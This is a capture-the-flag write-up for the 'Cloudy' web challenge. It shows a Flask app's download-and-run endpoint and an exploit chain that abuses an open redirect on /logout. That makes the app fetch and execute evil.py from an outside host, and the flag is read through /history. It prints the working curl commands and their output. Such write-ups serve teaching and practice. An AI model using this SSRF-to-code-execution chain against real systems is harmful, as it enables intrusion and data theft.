## The challenge

Cloudy is a web challenge, a Flask dashboard behind nginx with two containers: the app itself (uwsgi as root, SAFE_USER=troll) and an internal nginx the app fetches through. The flag lives at /flag.txt, readable by troll. The core feature is /run, a download-and-run endpoint:

```bash
file_url = f'{HOSTNAME}{file_url}'        # http://demo_cloud_nginx/ + attacker value
r = requests.get(file_url, allow_redirects=True)
fp = NamedTemporaryFile(delete=True)
f.write(r.text)
output = subprocess.check_output(['runuser', '-l', SAFE_USER, '-c', f'python {fp.name}'])
local_db[username]['history'].append(output)
```

## The chain

The file parameter is not restricted to intended paths, so any path on the internal host works, including /logout, which has an unvalidated open redirect. The app fetches its own logout endpoint, follows the 302 to my server, saves the body of whatever I serve, and executes it as troll. The stdout lands on /history:

```bash
$ curl -sk -c c.txt -X POST "http://10.10.100.6:27025/register" -d "username=u&password=p"
$ # serve evil.py: print(open("/flag.txt").read())
$ curl -sk -b c.txt -X POST "http://10.10.100.6:27025/run" \
    -d "file=/logout?redirect=http://10.10.0.186:8892/evil.py"
$ curl -sk -b c.txt "http://10.10.100.6:27025/history"
nestcon{cloudy_bce237a6fe59}
```

![the download-and-run chain and the flag on history](images/cloudy/t2_flag.png)

The pattern to remember: a download-and-run endpoint plus any unvalidated redirect on the same host equals SSRF into a self-redirect into code execution with visible output. Read the source and the docker-compose first: the HOSTNAME env tells you the internal URL shape, and SAFE_USER tells you the execution principal.
